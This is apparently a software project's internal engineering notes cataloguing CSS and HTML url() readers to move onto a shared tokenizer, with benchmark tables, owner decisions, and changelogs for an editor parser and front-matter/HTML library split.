### Family C: engine and theme composition. P5a; bytes, not security

| File: symbol | Reads | Callers | #22 | Bytes |
|---|---|---|---|---|
| theme/chain.mjs: `flattenCssImports`'s import loop | the `@import` chain of a caller-supplied `--css` sheet | 1 (lattice.js) | no | yes |
| core/leading-is.js: `splitSelectorList`, `leadingIsArms`, `splitLeadingTrivia`, `distributeLeadingIs` | selector lists and a leading `:is()`, for the engine's `packTheme`, pane twins and the Marp bundle | 3 | no | yes |
| core/pane-css.js: `skipToken`, `pullComments`, `widenForPanes` | strings, `url(` and comments while twinning pane selectors | 7 | no | yes |
| theme/contrast.js: the `light-dark()` and `var(--x)` reads | a token alias, per mode | 3 | no | no |
| components/surfaces.js; conformance/kinds/component.contract.js (both the naive strip) | selector text; component CSS | 2, 0 | no | no (tooling) |

### Family D: DOM and computed-style readers, one value at a time (islands). P5a

| File: symbol | Reads | Callers | #22 | Bytes |
|---|---|---|---|---|
| core/slide-camera.mjs: `CSS_OPAQUE`, the `@font-face` walk, `FACE_KEY_PROPS` (**moved in P5a, then reverted:** see below) | the deck sheet's comments and strings; its font faces and their descriptors | 4 | no | yes (camera images) |
| core/pdf-compose/read-slide.mjs: `bgUrl`, `urlOf`, the mask data URL, the `@font-face` source | computed `background-image`, `mask`, `src` values | 1 | no | yes (PDF) |
| core/image-painting.js `isBlockedHatch` | whether a picture's computed `background-image` holds a `url(` (eager on home, studio, playground) | 2 | no | yes |
| transformers/logo-marks.js `measureMark` | a mark's `--logo-mask:url('…')` style value | 1 | no | yes |
| transformers/prose-projection.mjs: the declaration reader's comment strip | comments in a declaration whose strings and addresses are already slots | 5 | no | yes (captions) |
| plugins/mermaid/mermaid.draw-shim.mjs (**moved, P2**: the runtime hands it the reader) | a face rule's `src` `url()` | 0 (loaded by name) | no | yes |

**The slide camera moves with (S) and (C), once its cold path is no slower than main's, measured (2026-11-22).** P5a moved
its readers onto `cssRules`, and the maker-checker found the font chain slower on every slide. A per-sheet cache made the
warm slides faster than main, but the first slide of each sheet stayed far slower, because the chain hands each step a new
string, and every string costs a full tokenizer pass. Measured in Node on the chain `captureSlideCanvas` runs, in its
order, fresh process each time:

| Sheet | main cold | P5a + cache cold | main warm | P5a + cache warm |
|---|---|---|---|---|
| dist/lattice-min.css (1.2 MB, a Studio frame's) + 30 host faces | 36-47 ms | 484-670 ms | 16-22 ms/slide | 9-15 ms/slide |
| dist/lattice.css (3 MB) | 58 ms | 394 ms | 30.7 ms/slide | 13.2 ms/slide |

One cold tokenizer pass over the 1.2 MB sheet alone takes 72-105 ms (314k tokens; under 1% of the bytes sit inside
`url()`), so no reader that tokenizes the whole sheet can match main's cold chain. The Studio's slide-map posters would
have paid it once per distinct frame sheet. The Segno desk chose to revert the camera to main's readers in P5a (it keeps
only the one-parser import, `cssParser` in place of the deleted `css-ref.generated.js`), and to move it in the P5a′ + P5b
PR behind two commits of their own: **(S)** a fast path for long plain runs in the tokenizer's driver, held by the css-tree
differential and a work-count test, with a bench scenario (HARD RULE #19); and **(C)** chain reuse, since a face-only
replace removes whole blocks and the next string's rules are the last string's with shifted offsets. The camera moves only
when cold is no slower than main on both sheets above.
| docs/src: card-ink-sampler.ts, photo-verdict.ts | a spotlight panel's computed `background-image` address | 1 each | no | no |
| docs/src: theme-fetch.ts, snapshot-cache.js (×2), single-slide-render.ts `absolutizeUrls` (eager on home) | rewrite each `url(fonts/…)` (or each relative `url()`) of a sheet the Studio stages | 1–2 each | no | no (the Studio's sheet text) |
| docs/src: calco/reader.ts (×4), calco/picture.ts (**moved, P2**: the host installs the reader, `CSS_READER`) | computed `background-image`, `mask` and paint values, for the PowerPoint export | 4, 1 | no | yes (PPTX) |

### Parsers already in the tree, which are not hand-written scans

| File | Parser | Note |
|---|---|---|
| export/player-prune.js, fonts/face-css.js | `css-tree` (a dependency), loaded lazily | face-css measured the cold `require('css-tree')` at 64 ms per CLI render, and falls back when it is absent |
| theme/parse.js | its own record parser, over `maskCssComments` | the theme round trip (`parseTheme` / `serializeTheme`) |
| `postcss` | in package.json | no `lib/` reader found by name; tooling only |

**Decided by the owner 2026-11-17: css-tree and theme/parse.js stay as the full-sheet reader until P5c lands; then
measure the P5 reader against them (the 64 ms cold require included) and put the choice to the owner.** The later
decision is followups.d/3042-p3-p5-css-tree-and-theme-parse.md.

**Reviewed and kept as it is.** core/accessibility-textures.js `TEXTURE_REF_RE` finds `url(#latt-…)` references in
style text that the runtime glues to SVG `fill` and `stroke` attribute values (lib/runtime/index.js
`referencedTextureSets`). It errs toward finding too much, and a miss is the bad side: a `url(#…)` with no pattern paints
black. A tokenizer read of the glued text would drop every reference after an unclosed comment or string in it, so it
would be worse than the regex, not better.

**Read HTML, not CSS: these move with the plan's "Later: HTML islands" row.** Each finds a `url(…)` in raw markup,
where a quote may be an entity (`&#39;`, `&quot;`) and the CSS sits inside an attribute value, so a CSS read first needs
the HTML read (`scanHtml`, html-ref-reader.js) to hand it the decoded value: core/image-aspect.js `BG_URL_RUN`,
core/image-dimensions.js `bgUrlOf`, core/logo-wall-pack.js (a mark's span HTML), core/bg-image.js (the `sample:`
resolver over `style` attributes) and transformers/prose-projection.mjs `URL_REF` (it rewrites `url(#id)` in markup by
the ids it knows, entity-quoted spellings included). docs/src/components/studio/web-image-hint.ts is markup-level too: it scans a deck's Markdown and
HTML source for a web address after any of several spellings (`![](`, `src=`, `url(`, `image-set(`, a Mermaid `img:`).

**Move in P5a′, when the tokenizer is a workspace library.** Two readers cannot import lib/core/css-tokens.js where it
lives (engineering/decisions/2026-10-11-codebase-structure.md; `npm run structure` refuses both):
- plugins/mermaid/mermaid.draw-shim.mjs reads a face's first `src` `url()` with a regex. A plugin reaches outside its
  folder only through `ctx`, a service or a workspace library, and the shim is handed no `ctx`.
- docs/src/lib/calco/reader.ts and picture.ts (the `@laticent/calco` library, layer 0) read computed `url()` values for
  the PowerPoint export; an import of lib/core (layer 1) is an upward import.
The owner decided on 2026-11-17 that they move inside P5, not as a follow-up: P5a′, its own PR between P5a and P5b, makes
the standard-language grammars a published workspace library, `@laticent/segno-languages` (a sibling of `@laticent/segno`
and `@laticent/segno-markdown`, one folder and one subpath export per language: `/css`, `/html`, `/front-matter`), and
moves these readers onto it. Lattice's own authoring syntax (the flowchart row, list text) stays in lib/core.

**Reviewed and kept, also:** core/rough-ink-dom.js's two `/url\s*\(/i` tests run only where `CSS.supports` is missing
(jsdom in the unit tests); rejecting anything url-shaped there is the conservative side of a color check, and a
tokenizer read would accept more.

**Found by the security spine's list.** `SANCTIONED_SPINE_READERS` in tools/check-ownership.js counts every hand-written
`url(` reader in `lib/` and `docs/src`; checked against it, the first census missed door-attr.mjs, css-url.js,
bg-image.js, rough-ink-dom.js and four docs files, now placed above. Each P5 move lowers or removes its entry there, and
the gate fails on a stale one.

**Left out, and why.** docs/src/components/chart-detail-layer.tsx and docs/src/playground/font-embed.js (named in the first
census) read no CSS: font-embed writes `@font-face` rules and tests a URL's path. export/export-scaffold.js, core/print-sheet.mjs, theme/serialize.js, lib/forms/index.js's token
checks, draw-frame-core.mjs, face-rule.js and face-css's builders WRITE CSS. plugins/resolve.js strips JavaScript
comments; payload-elision.js finds a `data:` opener in Markdown or HTML; code-door-core.mjs and mermaid.bake.js match
`<style>` elements as HTML; chart-rows.js, named-span.mjs and the video plugin read JSON-like records; lint-core.js's
probe leaves with lint-core (followups.d/3194-p1-squadra-replaces-lint-core.md).

### The split

About 50 readers in four families. Each move needs a seeded differential against the scan it replaces and a failing
arm; a Family A move needs a browser oracle and a checker; a Family B move needs `identity:check --strict` at 0. One PR
cannot hold that, so P5 ships in three, each on its own branch from `main` after the one before it merges (HARD RULE
#17), as the coordinator approved on 2026-11-17:

1. **P5a: the tokenizer, and Families C and D.** No #22 reader; bytes held by identity, and by the PDF, camera and
   caption checks where they apply.
2. **P5b: Family B.** Byte-identical exports (identity, captions, the Marp bundle, PDF fonts); if any byte changes,
   STOP with dark and light renders.
3. **P5c: Family A**, in this order: url-scheme, decl-value-safe, web-ref-readers, sanitize-diagram-svg, engine/css.js,
   css-comments.mjs, css-scan with its two gates and the import gate, layout/ai.js, plugin-css.mjs. Each gets a seeded
   differential, the inliner and rehost browser oracles, and one checker. No sanitizer's behavior changes; if one must,
   REPORT first and run the trio.

## P4b, step one: CodeMirror reads the model (2026-11-27)

**What changed.** The Studio's deck editor builds its syntax tree from the deck model, not from `@lezer/markdown`'s
grammar. `docs/src/lib/deck-language/deck-language.ts` is a Lezer `Parser` whose tree is read off the model's tape:
blocks from each slide's detail parse (the columns give every marker's position), inline nodes from the leaves the model
keeps with each slide. `Editor.tsx` installs `deckMarkdown()` where it installed `yamlFrontmatter({ content: markdown() })`.

**What the editor now reads as the engine does.** Math (`$a*b*c$` was emphasis inside it), `~~strikethrough~~` and GFM
tables (both plain text before, because the editor ran lang-markdown's CommonMark base), and the front matter, which is
the engine's (`FRONT_MATTER_FENCE`) rather than lang-yaml's frontmatter grammar. The YAML inside is still parsed by
lang-yaml, as a nested parse.

**The node names are Lezer Markdown's.** The tree uses the node set of `markdown({ base: markdownLanguage })`, so the
highlight style, the fold props, heading folds, HTML completion and the `Enter` / `Backspace` list keymap read it
unchanged. Five names are added: `Frontmatter`, `FrontmatterMark` and `FrontmatterContent` for the front matter, and
`LatticeBlock` and `LatticeInline` for plugin tokens (math's `$$` and `$`, the code record). A link reference
definition produces no token, so its `LinkReference` node is written from the definition the detail parse records,
inside the quote or list item that holds it.

**The inline parser.** `deckInlineOptions()` (docs/src/lib/deck-language/deck-inline.mjs) configures S2 as the engine's markdown-it:
`html`, `~~`, and every plugin inline rule at its manifest's anchor and triggers. The token adapter reads its
configuration off a markdown-it instance; an editor has none to read. `model-tokens.test.js` holds the two parsers to
the same tapes on every committed deck.

**Bytes.** The package entry is one module (`dist/index.mjs`), and a bundler keeps a module in one chunk: the eager
chunk that holds the block pass for the outline. So the first cut, which read the inline pass through that entry, put
it on the Studio's and the home page's eager JavaScript, +10,189 B gzipped on each, past both ceilings (CI's per-PR
allowance named the chunk). The deck language now imports the inline pass from its source modules, so only its own
chunk carries it, and `deckInlineOptions()` returns options rather than a parser built from the entry's class.

**Incremental, counted (HARD RULE #32).** Each slide's subtree is kept with the model's segment for that slide, which
`updateDeckModel` reuses when the edit is elsewhere, and the model rides on the tree, so the next parse finds it in
CodeMirror's fragments. A keystroke in the gallery's middle slide (60 KB, 120 slides) costs one model update, no parse
from nothing, one slide subtree built (38 of the tree's 4,071 nodes) and 119 reused. `deckTreeStats` counts these and
`deck-language.test.ts` holds them.

**A sliced parse costs one update (2026-11-28).** CodeMirror gives a transaction's parse 20 ms. When a stall spends it,
`takeTree` cuts the tree where a nested parse is pending (the document's start while an HTML parse waits, else the
front matter's YAML) and the next slice calls the deck parser again on the same text.
That call used to count a second update and walk every slide again: "a keystroke, counted" read 2 updates for 1
keystroke, 2 runs in 30 on clean `main` under load, and ejected #3593 from the queue. Now `DeckParse` returns the top node it built for
that model, keyed also by the inline parser so a change in the admitted plugins still rebuilds, and counts it in
`deckTreeStats.repeats`. That slice still parses the nested HTML and YAML again; only the deck work is saved. Two
tests with a clock that jumps 1 s per read force the split on every run, one through each kind of cut.

**Proof.** `deck-language.test.ts`: on 603 committed decks the tree is well formed, and every block range and inline
structure the model holds is a node with its range; 60 random edits on the gallery give the tree a build from nothing
gives; the keystroke counts above. `e2e/deck-language.spec.ts` drives the real Studio at 1440, 820 and 390 px:
highlighting and the list and quote keymap.

**The maker-checker review** found a setext heading's underline written as a NaN mark (a close token carries no map,
and the corpus has no setext heading), an entity check looser than markdown-it's entity rule (`&notit;`), a quoted
fence's code starting on the quote's space, no failing arm for the reference-label cache key, and no node for a
definition. Each is fixed with a test that fails without the fix. One item waits:
`followups.d/3599-p1-deck-language-admission-reparse.md`.

**Step two** builds Compose's document from the model and removes Compose's own markdown-it.

## D4: `/front-matter` and `/html`, each with a real reader (2026-12-01)

The owner chose, on #3596 D4, a follow-up PR that builds the package's `/front-matter` and `/html` parts and moves
their readers onto them, each with a failing arm. This section records the first part.

**`/front-matter` is the engine's fence.** The fence rule moved out of the register grammar
(lib/core/front-matter-grammar.js, which keeps the YAML `line` rule: that is Lattice's syntax) into
`@laticent/segno-languages/front-matter` (docs/src/lib/segno-markdown/front-matter/: grammar.ts, fence.generated.ts,
the driver fence.ts). lib/core/front-matter-fence.mjs is now a copy, as the CSS copies are (#3596 D3 C), with one
difference: it stays an ES module that imports nothing, so the build inlines the parser where the source imports it.
test/unit/core/segno-languages-copies.test.js holds the parser and the driver byte for byte, and `segno-lib:check`
fails on a stale copy. The inlined parser is byte-identical to the one the region held before the move.

**Its reader: the Studio's `FM_RE`** (docs/src/lib/front-matter.ts). That hand-written pattern and the engine
disagreed in two places, measured on 20,000 seeded sources (front-matter.test.ts):
- An opening `---` with a trailing blank (`--- `). The old pattern read a block, but the engine reads none. So the
  Inspector showed and edited settings that no render applied. The Studio now reads no block there either.
- A lone `\r` line end. The engine counts it, but the old pattern did not. The Studio's writers split the body on `\n`,
  so a block whose fence line ends in a lone `\r` still reads as no block in the Studio. That is a kept gap, documented
  at `fmExec`; no Lattice deck is written with lone `\r` line ends.
Everything else matches the engine: the BOM (which the engine drops at S0), `\r\n`, and the blank lines after the
block, which the Studio strips with it so the body stays flush.

**`/html` is the security reader's tokenizer, moved; one reader moves onto it (owner, 2026-12-01, "we do it the right
way", on the #3718 decision card).** The HTML grammar and `scanHtml`'s reader moved out of lib/core
(html-ref-grammar.js, deleted; html-ref-reader.js) into `@laticent/segno-languages/html` (html/grammar.ts,
parser.generated.ts, reader.ts, index.ts). lib/core/html-ref.generated.js and lib/core/html-ref-reader.js are now
CommonJS copies, written by `cjsCopy` and held byte for byte, as the CSS copies are. The parser is byte-identical to the
one lib/core held. The reader gained one output, `comments` (each comment the tokenizer ends, `<!--` to past `>`). Its
`tags` and `unsure` are unchanged, so the web-reference readers (HARD RULE #22) read exactly what they read before;
remote-ref.js's `scanHtml` does not pass `comments` on.

The D4 answer named three readers for `/html`. Only one reads HTML, so only one moved:
- **lib/core/code-door-core.mjs `carriedOf` moved.** It keeps a slide's `<style>` elements and comments when a code
  package redraws the slide. Its regex read three things HTML does not: a `<style>` inside an attribute value as an
  element, a `<!--` inside a `<textarea>` as a comment, and it missed a style element closed by `</style >`.
  test/unit/cli/code-door.test.js holds all three, and fails on the regex. A style element's end tag is read by the
  tokenizer (`</style a=">">`; the checker's case, which an `indexOf('>')` cut short and which swallowed the next slide).
  Where the reader reports `unsure`, what is carried can differ from what a browser builds, as with the regex (the
  checker measured 133 such sections in 30,000 seeded ones, against 6,664 the regex read wrong). It imports the package
  directly, as it already imports `@laticent/markup`. Cost: a bundle that imports `spliced` now carries the HTML parser
  (7.9 KB → 29.4 KB minified, 2.8 KB → 7.9 KB gzipped); the Studio loads it lazily, with the code-package runner.
- **lib/plugins/mermaid/mermaid.bake.js stays.** It rewrites ids in Mermaid's SVG output, which is XML. An HTML read
  puts every `<style>` inside `<svg>` in foreign content and reports it `unsure`, so it would read worse than the
  regex, which reads the one producer's well-formed output.
- **lib/core/payload-elision.js stays.** Its `OPENER` reads a `data:` URL value in Markdown (`](`) as well as in HTML
  and CSS, on purpose and narrowly (PR #3153, a checker's cases), at 25 ms on a 16 MB deck. An HTML reader cannot see a
  Markdown destination.
